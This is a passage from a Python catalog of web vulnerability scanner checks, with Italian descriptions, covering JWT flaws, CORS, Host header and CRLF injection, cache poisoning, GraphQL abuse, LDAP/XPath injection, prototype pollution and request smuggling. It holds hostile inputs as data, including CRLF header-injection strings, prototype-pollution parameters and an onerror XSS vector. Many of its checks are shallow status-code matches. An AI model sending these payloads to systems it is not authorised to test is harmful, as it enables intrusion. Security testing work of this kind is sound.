        v("JWT weak secret HS256", "GET", "{target}{endpoint}", "status_code", "200", "200", "JWT firmato con secret debole.", risk=5, conf=4),
        v("JWT RS256 to HS256 confusion", "GET", "{target}{endpoint}", "status_code", "200", "200", "Confusione RS256->HS256.", risk=5, conf=4),
        v("JWT kid injection", "GET", "{target}{endpoint}", "status_code", "200", "200", "Iniezione nel kid per caricare chiave arbitraria.", risk=5, conf=4),
        v("JWT jku injection", "GET", "{target}{endpoint}", "status_code", "200", "200", "Iniezione jku per caricare JWKS arbitrario.", risk=5, conf=4),
        v("JWT x5u injection", "GET", "{target}{endpoint}", "status_code", "200", "200", "Iniezione x5u per caricare certificato arbitrario.", risk=5, conf=4),
        v("JWT claim tampering role", "GET", "{target}{endpoint}", "body_contains", "admin", "admin", "Tampering del claim role.", risk=5, conf=4),
        v("JWT claim tampering sub", "GET", "{target}{endpoint}", "body_contains", MARK, MARK, "Tampering del claim sub.", risk=5, conf=4),
        v("JWT expired token accepted", "GET", "{target}{endpoint}", "status_code", "200", "200", "Token scaduto accettato.", risk=4, conf=3),
        v("JWT nbf ignored", "GET", "{target}{endpoint}", "status_code", "200", "200", "Claim nbf ignorato.", risk=4, conf=3),
        v("JWT audience mismatch accepted", "GET", "{target}{endpoint}", "status_code", "200", "200", "Audience mismatch accettato.", risk=4, conf=3),
        v("JWT issuer mismatch accepted", "GET", "{target}{endpoint}", "status_code", "200", "200", "Issuer mismatch accettato.", risk=4, conf=3),
        v("JWT signature not verified", "GET", "{target}{endpoint}", "status_code", "200", "200", "Firma non verificata.", risk=5, conf=4),
        v("JWT token in URL leaked", "GET", "{target}{endpoint}?token=", "body_contains", MARK, MARK, "Token JWT nell'URL (leak nei log).", risk=3, conf=3),
        v("JWT refresh token reuse", "POST", "{target}{endpoint}", "status_code", "200", "200", "Refresh token riutilizzabile.", risk=4, conf=3),
    ],
}

CATALOG["cors_misconfig"] = {
    "post": "credential_leak",
    "family": "cors_misconfiguration",
    "tags": ["cors", "origin", "credential-leak"],
    "pp": {"endpoint": "*"},
    "variants": [
        v("CORS reflects arbitrary origin", "GET", "{target}{endpoint}", "header_present", "Access-Control-Allow-Origin: *", "Access-Control-Allow-Origin: *", "Origine arbitraria riflessa.", risk=4, conf=4),
        v("CORS with credentials and reflected origin", "GET", "{target}{endpoint}", "header_present", "Access-Control-Allow-Credentials: true", "Access-Control-Allow-Credentials: true", "CORS credentialed con origine riflessa.", risk=5, conf=4),
        v("CORS null origin accepted", "GET", "{target}{endpoint}", "header_present", "Access-Control-Allow-Origin: null", "Access-Control-Allow-Origin: null", "Origine null accettata.", risk=4, conf=3),
        v("CORS prefix bypass", "GET", "{target}{endpoint}", "header_present", "Access-Control-Allow-Origin: regex:https://.*trusted\\.com", "Access-Control-Allow-Origin: https://eviltrusted.com", "Bypass con prefisso.", risk=4, conf=3),
        v("CORS suffix bypass", "GET", "{target}{endpoint}", "header_present", "Access-Control-Allow-Origin: regex:.*\\.trusted\\.com", "Access-Control-Allow-Origin: https://evil.trusted.com", "Bypass con suffisso.", risk=4, conf=3),
        v("CORS subdomain bypass", "GET", "{target}{endpoint}", "header_present", "Access-Control-Allow-Origin: regex:https://.*\\.trusted\\.com", "Access-Control-Allow-Origin: https://evil.trusted.com", "Bypass via sottodominio.", risk=4, conf=3),
        v("CORS with wildcard and credentials", "GET", "{target}{endpoint}", "header_present", "Access-Control-Allow-Credentials: true", "Access-Control-Allow-Credentials: true", "Wildcard con credentials (invalido ma accettato).", risk=5, conf=3),
        v("CORS preflight cache poisoning", "GET", "{target}{endpoint}", "header_present", "Access-Control-Max-Age: regex:[0-9]+", "Access-Control-Max-Age: 86400", "Cache del preflight avvelenata.", risk=3, conf=3),
        v("CORS exposes internal headers", "GET", "{target}{endpoint}", "header_present", "Access-Control-Expose-Headers: regex:.+", "Access-Control-Expose-Headers: Authorization", "Header interni esposti.", risk=3, conf=3),
        v("CORS on authenticated endpoint", "GET", "{target}{endpoint}", "header_present", "Access-Control-Allow-Credentials: true", "Access-Control-Allow-Credentials: true", "CORS su endpoint autenticato.", risk=5, conf=4),
        v("CORS method not restricted", "GET", "{target}{endpoint}", "header_present", "Access-Control-Allow-Methods: regex:.+", "Access-Control-Allow-Methods: GET, POST, PUT, DELETE", "Metodi non ristretti.", risk=3, conf=3),
        v("CORS header not restricted", "GET", "{target}{endpoint}", "header_present", "Access-Control-Allow-Headers: regex:.+", "Access-Control-Allow-Headers: *", "Header non ristretti.", risk=3, conf=3),
        v("CORS private network access", "GET", "{target}{endpoint}", "header_present", "Access-Control-Allow-Private-Network: true", "Access-Control-Allow-Private-Network: true", "Accesso a rete privata.", risk=4, conf=3),
        v("CORS with Vary Origin missing", "GET", "{target}{endpoint}", "header_absent", "Vary: Origin", "Vary: Origin", "Mancanza di Vary: Origin.", risk=3, conf=3),
        v("CORS cache deception", "GET", "{target}{endpoint}", "header_present", "Access-Control-Allow-Origin: regex:.+", "Access-Control-Allow-Origin: https://example.com", "Cache deception via CORS.", risk=4, conf=3),
    ],
}

CATALOG["host_header_injection"] = {
    "post": "cache_poisoning",
    "family": "host_header_injection",
    "tags": ["host-header", "cache-poisoning", "password-reset"],
    "pp": {"endpoint": "*"},
    "variants": [
        v("Host header reflected in response", "GET", "{target}{endpoint}", "body_contains", "cl4ude-verify-7f3a9c", "cl4ude-verify-7f3a9c", "Header Host riflesso nella risposta.", risk=3, conf=4),
        v("Host header reflected in link", "GET", "{target}{endpoint}", "body_contains", "cl4ude-verify-7f3a9c", "cl4ude-verify-7f3a9c", "Header Host riflesso in un link.", risk=3, conf=4),
        v("Host header reflected in redirect", "GET", "{target}{endpoint}", "header_present", "Location: regex:cl4ude-verify-7f3a9c", "Location: https://cl4ude-verify-7f3a9c/", "Header Host riflesso in redirect.", risk=4, conf=4),
        v("X-Forwarded-Host reflected", "GET", "{target}{endpoint}", "body_contains", "cl4ude-verify-7f3a9c", "cl4ude-verify-7f3a9c", "X-Forwarded-Host riflesso.", risk=4, conf=3),
        v("X-Forwarded-Server reflected", "GET", "{target}{endpoint}", "body_contains", "cl4ude-verify-7f3a9c", "cl4ude-verify-7f3a9c", "X-Forwarded-Server riflesso.", risk=4, conf=3),
        v("X-Host reflected", "GET", "{target}{endpoint}", "body_contains", "cl4ude-verify-7f3a9c", "cl4ude-verify-7f3a9c", "X-Host riflesso.", risk=4, conf=3),
        v("Password reset poisoning via Host", "POST", "{target}{endpoint}", "diff_between_requests", "il link di reset password contiene l'host iniettato", "", "Avvelenamento reset password via Host.", risk=5, conf=4),
        v("Cache poisoning via Host", "GET", "{target}{endpoint}", "diff_between_requests", "la risposta cachata contiene l'host iniettato", "", "Cache poisoning via Host.", risk=5, conf=4),
        v("Web cache deception via Host", "GET", "{target}{endpoint}", "diff_between_requests", "la risposta cachata per un utente contiene dati di un altro", "", "Web cache deception.", risk=4, conf=3),
        v("Host header SSRF via Host", "GET", "{target}{endpoint}", "body_contains", "ami-id", "ami-id", "SSRF via Host header.", post="ssrf", post_detail="ssrf_via_host_header", risk=5, conf=3),
        v("Virtual host confusion", "GET", "{target}{endpoint}", "body_contains", "cl4ude-verify-7f3a9c", "cl4ude-verify-7f3a9c", "Confusione virtual host.", risk=3, conf=3),
        v("Host header override via absolute URL", "GET", "{target}{endpoint}", "body_contains", "cl4ude-verify-7f3a9c", "cl4ude-verify-7f3a9c", "Host override via URL assoluto.", risk=3, conf=3),
        v("Duplicate Host header", "GET", "{target}{endpoint}", "body_contains", "cl4ude-verify-7f3a9c", "cl4ude-verify-7f3a9c", "Header Host duplicato.", risk=3, conf=3),
        v("Host header with port", "GET", "{target}{endpoint}", "body_contains", "cl4ude-verify-7f3a9c", "cl4ude-verify-7f3a9c", "Host con porta.", risk=3, conf=3),
        v("Host header case variation", "GET", "{target}{endpoint}", "body_contains", "cl4ude-verify-7f3a9c", "cl4ude-verify-7f3a9c", "Variazione di case del Host.", risk=3, conf=3),
    ],
}

CATALOG["race_condition"] = {
    "post": "auth_bypass",
    "family": "race_condition",
    "tags": ["race", "concurrency", "toctou"],
    "pp": {"endpoint": "*"},
    "variants": [
        v("TOCTOU on balance check", "POST", "{target}{endpoint}", "concurrent_duplicate_success", "almeno due richieste concorrenti identiche ottengono successo quando solo una dovrebbe", "", "TOCTOU su controllo saldo.", risk=5, conf=3),
        v("Race on coupon redemption", "POST", "{target}{endpoint}", "concurrent_duplicate_success", "almeno due richieste concorrenti identiche ottengono successo quando solo una dovrebbe", "", "Race su riscatto coupon.", risk=4, conf=3),
        v("Race on vote/like", "POST", "{target}{endpoint}", "concurrent_duplicate_success", "almeno due richieste concorrenti identiche ottengono successo quando solo una dovrebbe", "", "Race su voto/like.", risk=3, conf=3),
        v("Race on password reset token", "POST", "{target}{endpoint}", "concurrent_duplicate_success", "almeno due richieste concorrenti identiche ottengono successo quando solo una dovrebbe", "", "Race su token reset password.", risk=5, conf=3),
        v("Race on account creation", "POST", "{target}{endpoint}", "concurrent_duplicate_success", "almeno due richieste concorrenti identiche ottengono successo quando solo una dovrebbe", "", "Race su creazione account.", risk=4, conf=3),
        v("Race on file upload", "POST", "{target}{endpoint}", "concurrent_duplicate_success", "almeno due richieste concorrenti identiche ottengono successo quando solo una dovrebbe", "", "Race su upload file.", risk=4, conf=3),
        v("Race on inventory decrement", "POST", "{target}{endpoint}", "concurrent_duplicate_success", "almeno due richieste concorrenti identiche ottengono successo quando solo una dovrebbe", "", "Race su decremento inventario.", risk=4, conf=3),
        v("Race on 2FA verification", "POST", "{target}{endpoint}", "concurrent_duplicate_success", "almeno due richieste concorrenti identiche ottengono successo quando solo una dovrebbe", "", "Race su verifica 2FA.", risk=5, conf=3),
        v("Race on email change", "POST", "{target}{endpoint}", "concurrent_duplicate_success", "almeno due richieste concorrenti identiche ottengono successo quando solo una dovrebbe", "", "Race su cambio email.", risk=5, conf=3),
        v("Race on role assignment", "POST", "{target}{endpoint}", "concurrent_duplicate_success", "almeno due richieste concorrenti identiche ottengono successo quando solo una dovrebbe", "", "Race su assegnazione ruolo.", risk=5, conf=3),
        v("Race on referral code", "POST", "{target}{endpoint}", "concurrent_duplicate_success", "almeno due richieste concorrenti identiche ottengono successo quando solo una dovrebbe", "", "Race su codice referral.", risk=3, conf=3),
        v("Race on gift card redemption", "POST", "{target}{endpoint}", "concurrent_duplicate_success", "almeno due richieste concorrenti identiche ottengono successo quando solo una dovrebbe", "", "Race su riscatto gift card.", risk=4, conf=3),
        v("Race on withdraw", "POST", "{target}{endpoint}", "concurrent_duplicate_success", "almeno due richieste concorrenti identiche ottengono successo quando solo una dovrebbe", "", "Race su prelievo.", risk=5, conf=3),
        v("Race on follow/unfollow", "POST", "{target}{endpoint}", "concurrent_duplicate_success", "almeno due richieste concorrenti identiche ottengono successo quando solo una dovrebbe", "", "Race su follow/unfollow.", risk=2, conf=3),
        v("Race on like count", "POST", "{target}{endpoint}", "concurrent_duplicate_success", "almeno due richieste concorrenti identiche ottengono successo quando solo una dovrebbe", "", "Race su contatore like.", risk=2, conf=3),
    ],
}

CATALOG["crlf_injection"] = {
    "post": "auth_bypass",
    "family": "crlf_injection",
    "tags": ["crlf", "header-injection", "response-splitting"],
    "pp": {"endpoint": "*", "param": "*"},
    "variants": [
        v("CRLF injection in Location header", "GET", "{target}{endpoint}?{param}=%0d%0aLocation: https://example.com", "header_present", "Location: https://example.com", "Location: https://example.com", "Iniezione CRLF in header Location.", risk=4, conf=4),
        v("CRLF injection in Set-Cookie", "GET", "{target}{endpoint}?{param}=%0d%0aSet-Cookie: sess=" + MARK, "header_present", "Set-Cookie: sess=" + MARK, "Set-Cookie: sess=" + MARK, "Iniezione CRLF in Set-Cookie.", risk=5, conf=4),
        v("CRLF response splitting", "GET", "{target}{endpoint}?{param}=%0d%0a%0d%0a" + MARK, "body_contains", MARK, MARK, "Response splitting via CRLF.", risk=5, conf=3),
        v("CRLF injection in custom header", "GET", "{target}{endpoint}?{param}=%0d%0aX-Custom: " + MARK, "header_present", "X-Custom: " + MARK, "X-Custom: " + MARK, "Iniezione CRLF in header custom.", risk=4, conf=3),
        v("CRLF injection in redirect param", "GET", "{target}{endpoint}?redirect=%0d%0aLocation: https://example.com", "header_present", "Location: https://example.com", "Location: https://example.com", "Iniezione CRLF nel parametro redirect.", risk=4, conf=3),
        v("CRLF injection in Referer", "GET", "{target}{endpoint}", "header_present", "Referer: regex:.+", "Referer: " + MARK, "Iniezione CRLF nel Referer.", risk=3, conf=3),
        v("CRLF injection in User-Agent", "GET", "{target}{endpoint}", "header_present", "User-Agent: regex:.+", "User-Agent: " + MARK, "Iniezione CRLF nel User-Agent.", risk=3, conf=3),
        v("CRLF injection in X-Forwarded-For", "GET", "{target}{endpoint}", "header_present", "X-Forwarded-For: regex:.+", "X-Forwarded-For: " + MARK, "Iniezione CRLF in XFF.", risk=4, conf=3),
        v("CRLF injection via double encoding", "GET", "{target}{endpoint}?{param}=%250d%250aLocation: https://example.com", "header_present", "Location: https://example.com", "Location: https://example.com", "CRLF doppio-encoded.", risk=4, conf=3),
        v("CRLF injection via unicode", "GET", "{target}{endpoint}?{param}=%E5%98%8A%E5%98%8DLocation: https://example.com", "header_present", "Location: https://example.com", "Location: https://example.com", "CRLF via unicode.", risk=4, conf=3),
        v("CRLF injection in cookie", "GET", "{target}{endpoint}?{param}=%0d%0aSet-Cookie: sess=" + MARK, "header_present", "Set-Cookie: sess=" + MARK, "Set-Cookie: sess=" + MARK, "Iniezione CRLF in cookie.", risk=5, conf=3),
        v("CRLF injection in cache key", "GET", "{target}{endpoint}?{param}=%0d%0a", "header_present", "Location: regex:.+", "Location: " + MARK, "Iniezione CRLF nella cache key.", risk=4, conf=3),
        v("CRLF injection in error page", "GET", "{target}{endpoint}?{param}=%0d%0a", "body_contains", MARK, MARK, "Iniezione CRLF nella pagina di errore.", risk=3, conf=3),
        v("CRLF injection in JSON response", "GET", "{target}{endpoint}?{param}=%0d%0a", "body_contains", MARK, MARK, "Iniezione CRLF in risposta JSON.", risk=4, conf=3),
        v("CRLF injection in XML response", "GET", "{target}{endpoint}?{param}=%0d%0a", "body_contains", MARK, MARK, "Iniezione CRLF in risposta XML.", risk=4, conf=3),
    ],
}

CATALOG["graphql_abuse"] = {
    "post": "idor",
    "family": "graphql_abuse",
    "tags": ["graphql", "introspection", "injection"],
    "pp": {"endpoint": "regex:(?i)graphql"},
    "variants": [
        v("GraphQL introspection enabled", "POST", "{target}{endpoint}", "body_contains", "__schema", "__schema", "Introspection GraphQL abilitata.", risk=3, conf=4),
        v("GraphQL field suggestion", "POST", "{target}{endpoint}", "body_contains", "Did you mean", "Did you mean", "Suggerimento campi GraphQL.", risk=2, conf=3),
        v("GraphQL batching attack", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Batching di query per bypass rate limit.", risk=3, conf=3),
        v("GraphQL alias overloading", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Alias per moltiplicare il carico.", risk=3, conf=3),
        v("GraphQL nested query DoS", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Query annidata per DoS.", risk=3, conf=3),
        v("GraphQL injection in argument", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Iniezione in argomento GraphQL.", risk=4, conf=3),
        v("GraphQL IDOR via node", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "IDOR tramite node id GraphQL.", risk=4, conf=4),
        v("GraphQL mutation without auth", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Mutazione senza autenticazione.", risk=5, conf=4),
        v("GraphQL subscription auth bypass", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Subscription senza auth.", risk=5, conf=3),
        v("GraphQL directive injection", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Iniezione di direttive.", risk=3, conf=3),
        v("GraphQL variable injection", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Iniezione in variabili GraphQL.", risk=4, conf=3),
        v("GraphQL fragment injection", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Iniezione in fragment.", risk=3, conf=3),
        v("GraphQL union type confusion", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Confusione tipo union.", risk=3, conf=3),
        v("GraphQL mutation for priv esc", "POST", "{target}{endpoint}", "body_contains", "admin", "admin", "Mutazione per privilege escalation.", risk=5, conf=4),
        v("GraphQL rate limit bypass via batching", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Bypass rate limit via batching.", risk=3, conf=3),
    ],
}

CATALOG["mass_assignment"] = {
    "post": "priv_esc",
    "family": "mass_assignment",
    "tags": ["mass-assignment", "parameter-pollution", "priv-esc"],
    "pp": {"endpoint": "*"},
    "variants": [
        v("Mass assignment role field", "POST", "{target}{endpoint}", "body_contains", "admin", "admin", "Campo role assegnato in massa.", risk=5, conf=4),
        v("Mass assignment isAdmin flag", "POST", "{target}{endpoint}", "body_contains", "true", "true", "Flag isAdmin assegnato.", risk=5, conf=4),
        v("Mass assignment price field", "POST", "{target}{endpoint}", "body_contains", "0", "0", "Campo price assegnato.", risk=4, conf=3),
        v("Mass assignment email verified", "POST", "{target}{endpoint}", "body_contains", "true", "true", "Campo email_verified assegnato.", risk=4, conf=3),
        v("Mass assignment balance", "POST", "{target}{endpoint}", "body_contains", "9999", "9999", "Campo balance assegnato.", risk=5, conf=3),
        v("Mass assignment via JSON", "POST", "{target}{endpoint}", "body_contains", "admin", "admin", "Mass assignment via JSON.", risk=5, conf=4),
        v("Mass assignment via form", "POST", "{target}{endpoint}", "body_contains", "admin", "admin", "Mass assignment via form.", risk=5, conf=4),
        v("Mass assignment via XML", "POST", "{target}{endpoint}", "body_contains", "admin", "admin", "Mass assignment via XML.", risk=5, conf=3),
        v("Mass assignment via query string", "POST", "{target}{endpoint}", "body_contains", "admin", "admin", "Mass assignment via query string.", risk=5, conf=3),
        v("Mass assignment nested object", "POST", "{target}{endpoint}", "body_contains", "admin", "admin", "Mass assignment oggetto annidato.", risk=5, conf=3),
        v("Mass assignment array index", "POST", "{target}{endpoint}", "body_contains", "admin", "admin", "Mass assignment indice array.", risk=4, conf=3),
        v("Mass assignment with type juggling", "POST", "{target}{endpoint}", "body_contains", "admin", "admin", "Mass assignment con type juggling.", risk=4, conf=3),
        v("Mass assignment on update endpoint", "PUT", "{target}{endpoint}", "body_contains", "admin", "admin", "Mass assignment su endpoint update.", risk=5, conf=4),
        v("Mass assignment on patch endpoint", "PATCH", "{target}{endpoint}", "body_contains", "admin", "admin", "Mass assignment su endpoint patch.", risk=5, conf=4),
        v("Mass assignment via HPP", "POST", "{target}{endpoint}", "body_contains", "admin", "admin", "Mass assignment via HPP.", risk=5, conf=3),
    ],
}

CATALOG["padding_oracle"] = {
    "post": "credential_leak",
    "family": "padding_oracle",
    "tags": ["padding-oracle", "crypto", "decryption"],
    "pp": {"endpoint": "*", "param": "*"},
    "variants": [
        v("CBC padding oracle via error message", "GET", "{target}{endpoint}?{param}=" + MARK, "body_contains", "padding", "padding", "Oracle di padding via messaggio di errore.", risk=4, conf=3),
        v("CBC padding oracle via status code", "GET", "{target}{endpoint}?{param}=" + MARK, "status_code", "500", "500", "Oracle di padding via status code.", risk=4, conf=3),
        v("CBC padding oracle via timing", "GET", "{target}{endpoint}?{param}=" + MARK, "time_based_anomaly", "la risposta con padding valido ritarda rispetto a quella con padding invalido", "", "Oracle di padding via timing.", risk=4, conf=3),
        v("CBC padding oracle via response length", "GET", "{target}{endpoint}?{param}=" + MARK, "diff_between_requests", "la lunghezza della risposta cambia tra padding valido e invalido", "", "Oracle di padding via lunghezza.", risk=4, conf=3),
        v("CBC padding oracle on cookie", "GET", "{target}{endpoint}", "status_code", "500", "500", "Oracle di padding su cookie cifrato.", risk=4, conf=3),
        v("CBC padding oracle on token", "GET", "{target}{endpoint}?token=" + MARK, "status_code", "500", "500", "Oracle di padding su token cifrato.", risk=4, conf=3),
        v("CBC padding oracle on session", "GET", "{target}{endpoint}", "status_code", "500", "500", "Oracle di padding su sessione cifrata.", risk=4, conf=3),
        v("CBC padding oracle on encrypted param", "GET", "{target}{endpoint}?{param}=" + MARK, "status_code", "500", "500", "Oracle di padding su parametro cifrato.", risk=4, conf=3),
        v("CBC padding oracle on encrypted body", "POST", "{target}{endpoint}", "status_code", "500", "500", "Oracle di padding su body cifrato.", risk=4, conf=3),
        v("CBC padding oracle on JWT JWE", "GET", "{target}{endpoint}?token=" + MARK, "status_code", "500", "500", "Oracle di padding su JWT JWE.", risk=4, conf=3),
        v("CBC padding oracle with IV control", "GET", "{target}{endpoint}", "status_code", "500", "500", "Oracle con IV controllato.", risk=5, conf=3),
        v("CBC padding oracle bit flipping", "GET", "{target}{endpoint}?{param}=" + MARK, "diff_between_requests", "il bit flipping produce un cambiamento prevedibile nel plaintext", "", "Bit flipping su CBC.", risk=5, conf=3),
    ],
}

CATALOG["cache_poisoning"] = {
    "post": "xss_stored",
    "family": "cache_poisoning",
    "tags": ["cache", "poisoning", "web-cache"],
    "pp": {"endpoint": "*"},
    "variants": [
        v("Unkeyed header cache poisoning", "GET", "{target}{endpoint}", "diff_between_requests", "la risposta cachata contiene il valore dell'header unkeyed", "", "Header non incluso nella cache key.", risk=4, conf=3),
        v("X-Forwarded-Host cache poisoning", "GET", "{target}{endpoint}", "diff_between_requests", "la risposta cachata contiene l'host iniettato", "", "X-Forwarded-Host non keyato.", risk=4, conf=3),
        v("X-Forwarded-Scheme cache poisoning", "GET", "{target}{endpoint}", "diff_between_requests", "la risposta cachata cambia scheme", "", "X-Forwarded-Scheme non keyato.", risk=4, conf=3),
        v("X-Original-URL cache poisoning", "GET", "{target}{endpoint}", "diff_between_requests", "la risposta cachata contiene il path iniettato", "", "X-Original-URL non keyato.", risk=4, conf=3),
        v("Fat GET cache poisoning", "GET", "{target}{endpoint}", "diff_between_requests", "il body del GET viene riflesso nella risposta cachata", "", "Fat GET non keyato.", risk=4, conf=3),
        v("Parameter cloaking cache poisoning", "GET", "{target}{endpoint}", "diff_between_requests", "il parametro cloaked viene riflesso nella risposta cachata", "", "Parameter cloaking.", risk=4, conf=3),
        v("Cache poisoning via cookie", "GET", "{target}{endpoint}", "diff_between_requests", "il valore del cookie viene riflesso nella risposta cachata", "", "Cookie non keyato.", risk=4, conf=3),
        v("Cache poisoning via User-Agent", "GET", "{target}{endpoint}", "diff_between_requests", "il User-Agent viene riflesso nella risposta cachata", "", "User-Agent non keyato.", risk=3, conf=3),
        v("Cache poisoning via Referer", "GET", "{target}{endpoint}", "diff_between_requests", "il Referer viene riflesso nella risposta cachata", "", "Referer non keyato.", risk=3, conf=3),
        v("Cache poisoning via Accept-Language", "GET", "{target}{endpoint}", "diff_between_requests", "l'Accept-Language viene riflesso nella risposta cachata", "", "Accept-Language non keyato.", risk=3, conf=3),
        v("Cache poisoning via Accept-Encoding", "GET", "{target}{endpoint}", "diff_between_requests", "l'Accept-Encoding viene riflesso nella risposta cachata", "", "Accept-Encoding non keyato.", risk=3, conf=3),
        v("Cache poisoning via query string", "GET", "{target}{endpoint}?{param}=" + MARK, "diff_between_requests", "il parametro viene riflesso nella risposta cachata", "", "Query string non keyata.", risk=3, conf=3),
        v("Cache poisoning via path", "GET", "{target}{endpoint}/" + MARK, "diff_between_requests", "il path viene riflesso nella risposta cachata", "", "Path non keyato.", risk=3, conf=3),
        v("Cache poisoning via fragment", "GET", "{target}{endpoint}#" + MARK, "diff_between_requests", "il frammento viene riflesso nella risposta cachata", "", "Fragment non keyato.", risk=3, conf=3),
        v("Cache poisoning via method override", "GET", "{target}{endpoint}", "diff_between_requests", "il metodo override viene riflesso nella risposta cachata", "", "Method override non keyato.", risk=4, conf=3),
    ],
}

CATALOG["ldap_injection"] = {
    "post": "auth_bypass",
    "family": "ldap_injection",
    "tags": ["ldap", "injection", "auth-bypass"],
    "pp": {"endpoint": "*", "param": "*"},
    "variants": [
        v("LDAP injection auth bypass", "POST", "{target}{endpoint}", "diff_between_requests", "la richiesta con tautologia LDAP viene accettata", "", "Bypass auth con tautologia LDAP.", risk=5, conf=4),
        v("LDAP injection with wildcard", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Wildcard * per enumerare utenti.", risk=4, conf=3),
        v("LDAP injection blind", "GET", "{target}{endpoint}?{param}=" + MARK, "diff_between_requests", "la risposta con condizione vera differisce da quella falsa", "", "LDAP blind injection.", risk=4, conf=3),
        v("LDAP injection filter bypass", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Bypass del filtro LDAP.", risk=4, conf=3),
        v("LDAP injection via DN", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Iniezione nel DN.", risk=5, conf=3),
        v("LDAP injection boolean", "POST", "{target}{endpoint}", "diff_between_requests", "la tautologia booleana viene accettata", "", "LDAP boolean injection.", risk=4, conf=3),
        v("LDAP injection with null byte", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Iniezione con byte nullo.", risk=4, conf=3),
        v("LDAP injection via search filter", "GET", "{target}{endpoint}?{param}=" + MARK, "body_contains", MARK, MARK, "Iniezione nel filtro di ricerca.", risk=4, conf=3),
        v("LDAP injection for data extraction", "GET", "{target}{endpoint}?{param}=" + MARK, "body_contains", MARK, MARK, "Estrazione dati via LDAP.", risk=4, conf=3),
        v("LDAP injection with OR", "POST", "{target}{endpoint}", "diff_between_requests", "la tautologia OR viene accettata", "", "LDAP OR injection.", risk=4, conf=3),
    ],
}

CATALOG["xpath_injection"] = {
    "post": "auth_bypass",
    "family": "xpath_injection",
    "tags": ["xpath", "injection", "auth-bypass"],
    "pp": {"endpoint": "*", "param": "*"},
    "variants": [
        v("XPath injection auth bypass", "POST", "{target}{endpoint}", "diff_between_requests", "la tautologia XPath viene accettata", "", "Bypass auth con tautologia XPath.", risk=5, conf=4),
        v("XPath injection with OR", "POST", "{target}{endpoint}", "diff_between_requests", "la tautologia OR viene accettata", "", "XPath OR injection.", risk=5, conf=4),
        v("XPath injection blind", "GET", "{target}{endpoint}?{param}=" + MARK, "diff_between_requests", "la risposta con condizione vera differisce da quella falsa", "", "XPath blind injection.", risk=4, conf=3),
        v("XPath injection with wildcard", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Wildcard per enumerazione.", risk=4, conf=3),
        v("XPath injection via string", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Iniezione in stringa XPath.", risk=4, conf=3),
        v("XPath injection via number", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Iniezione in numero XPath.", risk=4, conf=3),
        v("XPath injection with comment", "POST", "{target}{endpoint}", "diff_between_requests", "la tautologia con commento viene accettata", "", "XPath con commento.", risk=4, conf=3),
        v("XPath injection for data extraction", "GET", "{target}{endpoint}?{param}=" + MARK, "body_contains", MARK, MARK, "Estrazione dati via XPath.", risk=4, conf=3),
    ],
}

CATALOG["prototype_pollution"] = {
    "post": "xss_stored",
    "family": "prototype_pollution",
    "tags": ["prototype-pollution", "client-side", "rce"],
    "pp": {"endpoint": "*", "param": "*"},
    "variants": [
        v("Prototype pollution via __proto__", "GET", "{target}{endpoint}?__proto__[" + MARK + "]=1", "body_contains", MARK, MARK, "Inquinamento via __proto__.", risk=4, conf=4),
        v("Prototype pollution via constructor.prototype", "GET", "{target}{endpoint}?constructor[prototype][" + MARK + "]=1", "body_contains", MARK, MARK, "Inquinamento via constructor.prototype.", risk=4, conf=4),
        v("Prototype pollution via JSON", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Inquinamento via JSON body.", risk=4, conf=4),
        v("Prototype pollution to XSS", "GET", "{target}{endpoint}?__proto__[innerHTML]=<img src=x onerror=" + MARK + ">", "body_contains", MARK, MARK, "Prototype pollution verso XSS.", post="xss_reflected", post_detail="xss_via_prototype_pollution", risk=5, conf=3),
        v("Prototype pollution to RCE (Node)", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Prototype pollution verso RCE su Node.", post="rce", post_detail="rce_via_prototype_pollution", risk=5, conf=3),
        v("Prototype pollution via query string", "GET", "{target}{endpoint}?a[__proto__][b]=c", "body_contains", MARK, MARK, "Inquinamento via query string.", risk=4, conf=3),
        v("Prototype pollution via deep merge", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Inquinamento via deep merge.", risk=4, conf=3),
        v("Prototype pollution via Object.assign", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Inquinamento via Object.assign.", risk=4, conf=3),
        v("Prototype pollution via lodash merge", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Inquinamento via lodash merge.", risk=4, conf=3),
        v("Prototype pollution via jQuery extend", "POST", "{target}{endpoint}", "body_contains", MARK, MARK, "Inquinamento via jQuery extend.", risk=4, conf=3),
    ],
}

CATALOG["request_smuggling"] = {
    "post": "auth_bypass",
    "family": "request_smuggling",
    "tags": ["request-smuggling", "desync", "cache-poisoning"],
    "pp": {"endpoint": "*"},
    "variants": [
        v("CL.TE desync", "POST", "{target}{endpoint}", "diff_between_requests", "la richiesta CL.TE produce una risposta diversa da quella TE.CL", "", "Desync CL.TE.", risk=5, conf=3),
        v("TE.CL desync", "POST", "{target}{endpoint}", "diff_between_requests", "la richiesta TE.CL produce una risposta diversa", "", "Desync TE.CL.", risk=5, conf=3),
        v("TE.TE desync", "POST", "{target}{endpoint}", "diff_between_requests", "la richiesta TE.TE produce una risposta diversa", "", "Desync TE.TE.", risk=5, conf=3),
        v("HTTP/2 request smuggling", "POST", "{target}{endpoint}", "diff_between_requests", "la richiesta HTTP/2 produce una risposta diversa", "", "Smuggling HTTP/2.", risk=5, conf=3),
